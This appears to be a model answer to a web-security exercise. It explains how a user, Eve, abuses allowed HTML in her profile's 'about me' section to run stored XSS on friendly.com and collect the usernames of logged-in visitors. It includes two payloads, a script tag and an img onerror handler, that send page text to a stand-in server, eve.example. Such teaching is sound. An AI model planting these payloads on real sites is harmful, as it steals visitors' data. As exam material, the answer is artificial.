# Answer A: Privacy Violation via Stored XSS

Eve can use the allowed HTML in her **about me** section to store a malicious script on her profile page. When another logged-in user visits Eve’s profile, the script is served from `friendly.com` and executes in that visitor’s browser under the `friendly.com` origin.

Because the page displays the logged-in user’s username in the corner, Eve’s script can read that username from the DOM and send it to Eve’s own server. For example, a payload could be:

```html
<script>
  const username = document.body.innerText.match(/some pattern/)[0];
  new Image().src =
    "https://eve.example/collect?u=" + encodeURIComponent(username);
</script>
```

If `<script>` tags are filtered, Eve may use an event-handler payload such as:

```html
<img src="x" onerror="
  new Image().src='https://eve.example/collect?u=' +
  encodeURIComponent(document.body.innerText);
">
```

More precisely:

1. The about-me content is stored and displayed to every visitor of Eve’s profile.
2. The browser executes Eve’s code as part of the `friendly.com` page, in the visitor’s authenticated session.
3. Since the visitor’s username is displayed on that same page, Eve’s code can read it from the DOM.
4. The code exfiltrates the username by making a request to Eve’s server, e.g. by loading an image with the username in the query string. The same-origin policy does not prevent this outbound request; Eve only needs her server to log the request.
5. Eve repeats this for every visitor, thereby learning the usernames of users who viewed her profile, violating the stated privacy property.
